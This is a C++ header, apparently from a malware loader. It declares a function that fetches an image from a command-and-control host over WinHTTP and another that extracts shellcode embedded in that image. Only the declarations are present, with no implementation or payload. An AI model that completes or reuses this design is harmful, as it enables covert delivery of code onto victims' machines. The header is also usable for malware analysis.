#pragma once
#include <windows.h>
#include <winhttp.h>
#include "crt/vector.h"
#include "crt/Mystring.h"

struct ImageInfo {
    Vector<BYTE> ImageBlob;
    Vector<BYTE> shellcode;
};

ImageInfo GetImage(const wchar_t* C2_HOST, const INTERNET_PORT C2_PORT);
ImageInfo ExtractShellCode(const Vector<BYTE>& ImageBlob);
